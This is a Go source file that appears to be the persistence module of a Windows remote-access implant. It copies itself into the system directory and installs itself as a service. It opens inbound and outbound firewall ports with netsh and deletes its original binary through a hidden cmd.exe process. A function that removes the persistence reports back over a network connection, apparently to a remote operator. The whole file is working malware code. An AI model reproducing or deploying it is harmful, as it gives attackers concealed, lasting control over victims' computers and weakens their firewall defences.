package main

import (
	"github.com/kardianos/service"
	"golang.org/x/sys/windows"
	"os/exec"
	"unsafe"
	"net"
	"io"
	"os"
)

func checkPersistence() bool{
	if binPath == exePath{
		return true
	}
	return false
}

// Windows API call to create a new process that removes a file
func removeFile(filePath string) bool{
	var sI windows.StartupInfo
	var pI windows.ProcessInformation
	sI.Cb = uint32(unsafe.Sizeof(sI))
	sI.Flags = windows.STARTF_USESHOWWINDOW
	sI.ShowWindow = windows.SW_HIDE
	argv := windows.StringToUTF16Ptr(os.Getenv("windir")+"\\System32\\cmd.exe /c timeout /t 4 && del "+filePath)
	if err := windows.CreateProcess(
		nil,
		argv,
		nil,
		nil,
		true,
		windows.CREATE_NO_WINDOW,
		nil,
		nil,
		&sI,
		&pI,
	); err != nil {
		return false
	}
	defer windows.CloseHandle(pI.Process)
	defer windows.CloseHandle(pI.Thread)
	return true
}

func createPersistence(){
	// copy executable to C:\Windows\System32 dir
	ogFile,err := os.Open(binPath)
	if err != nil{
		removeFile(binPath)
		os.Exit(0)
	}
	defer ogFile.Close()
	newFile,err := os.Create(exePath)
	if err != nil{
		removeFile(binPath)
		os.Exit(0)
	}
	defer newFile.Close()
	if _,err := io.Copy(newFile,ogFile); err != nil{
		removeFile(binPath)
		os.Exit(0)
	}
	ogFile.Close()
	newFile.Close()

	// create new windows service...
	svcConfig := &service.Config{
		Name: svcName,
		DisplayName: svcDisplay,
		Description: svcDesc,
		Executable: exePath,
	}
	svc,err := service.New(&program{},svcConfig)
	if err != nil{
		removeFile(binPath)
		removeFile(exePath)
		os.Exit(0)
	}
	if err := svc.Install(); err != nil{
		removeFile(binPath)
		removeFile(exePath)
		os.Exit(0)
	}

	// create firewall rules
	exec.Command("netsh","advfirewall","firewall","add","rule","name="+ruleName,"dir=in","action=allow","protocol=TCP","localport="+port).Run()	
	exec.Command("netsh","advfirewall","firewall","add","rule","name="+ruleName,"dir=out","action=allow","protocol=TCP","localport="+port).Run()

	// attempt to start the service...
	svc.Start()

	// remove original binary and exit
	removeFile(binPath)
	os.Exit(0)
}

func removePersistence(conn net.Conn){
	// remove service...
	svcConfig := &service.Config{
		Name:svcName,
	}
	if svc,err := service.New(&program{},svcConfig); err != nil{
		conn.Write([]byte("[!] Couldnt open service, aborting persistence removal...\n\n"))
		return
	} else{
		if err := svc.Uninstall(); err != nil{
			conn.Write([]byte("[!] Couldnt remove service, aborting persistence removal...\n\n"))
			return
		} else{
			conn.Write([]byte("[+] Service successfully removed\n"))
		}
	}

	// remove binary and exit
	if !removeFile(binPath){
		conn.Write([]byte("[!] Error creating process for binary removal\n"))
	} else{
		conn.Write([]byte("[+] Successfully created process for binary removal\n"))
	}
	conn.Write([]byte("[+] Persistence removal process completed, shutting down conn...\n\n"))
	os.Exit(0)
}
